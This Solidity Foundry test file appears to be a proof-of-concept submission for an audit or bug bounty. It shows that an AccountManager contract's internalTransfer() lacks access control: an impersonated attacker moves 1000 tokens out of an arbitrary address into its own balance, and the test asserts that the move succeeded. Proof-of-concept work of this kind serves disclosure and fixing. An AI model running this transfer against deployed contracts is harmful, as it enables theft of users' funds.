// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import { Test } from "forge-std/Test.sol";
import { PoCTestBase } from "../test-helpers/PoCTestBase.sol";
import { IAccountManager } from "../../src/interfaces/IAccountManager.sol";

contract PoC is PoCTestBase {
    address attacker;
    address fakeSender;
    address token;

    function setUp() public override {
        super.setUp();

        attacker = makeAddr("attacker");
        vm.label(attacker, "Attacker");

        fakeSender = address(0x0000000000000000000000000000000000000001);
        token = address(mockToken); // `mockToken` should be available from base test
    }

    function submissionValidity() public {
        vm.startPrank(attacker);

        // Exploit the lack of access control on internalTransfer()
        accountManager.internalTransfer(fakeSender, attacker, token, 1000 ether);

        uint256 balance = accountManager.getAccountBalance(attacker, token);

        assertEq(balance, 1000 ether, "Exploit failed: attacker balance mismatch");

        vm.stopPrank();
    }
}
